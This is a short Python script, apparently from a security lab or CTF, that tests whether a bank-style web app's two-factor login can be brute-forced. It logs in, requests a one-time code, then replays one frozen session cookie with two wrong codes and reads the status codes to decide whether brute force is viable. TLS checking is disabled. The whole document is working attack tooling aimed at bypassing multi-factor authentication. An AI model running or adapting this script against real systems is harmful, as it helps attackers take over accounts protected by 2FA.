#!/usr/bin/env python3
"""
MFA cookie-replay tester.
Sends two wrong OTPs with the SAME frozen session cookie.
  both 401  -> session is client-side, replay keeps the code alive -> brute force viable
  2nd  404  -> code deleted server-side, replay is dead -> brute force won't work
"""
import requests, urllib3
urllib3.disable_warnings()

# ---- fill in per target ----
B          = "https://TARGET_IP:PORT"
LOGIN_EP   = "/api/bank-login"
OTP_EP     = "/api/send-2fa"
VERIFY_EP  = "/api/verify-2fa"
LOGIN_JSON = {"account_id": "", "pin": ""}
OTP_JSON   = {"otp_email": ""}
# ----------------------------

s = requests.Session(); s.verify = False
print("login:", s.post(B + LOGIN_EP, json=LOGIN_JSON).json())
print("otp  :", s.post(B + OTP_EP,   json=OTP_JSON).json())

cookie = {"session": s.cookies.get("session")}          # freeze it
r1 = requests.post(B + VERIFY_EP, json={"code": "000000"}, cookies=cookie, verify=False)
r2 = requests.post(B + VERIFY_EP, json={"code": "111111"}, cookies=cookie, verify=False)
print("try1:", r1.status_code, r1.text.strip())
print("try2:", r2.status_code, r2.text.strip())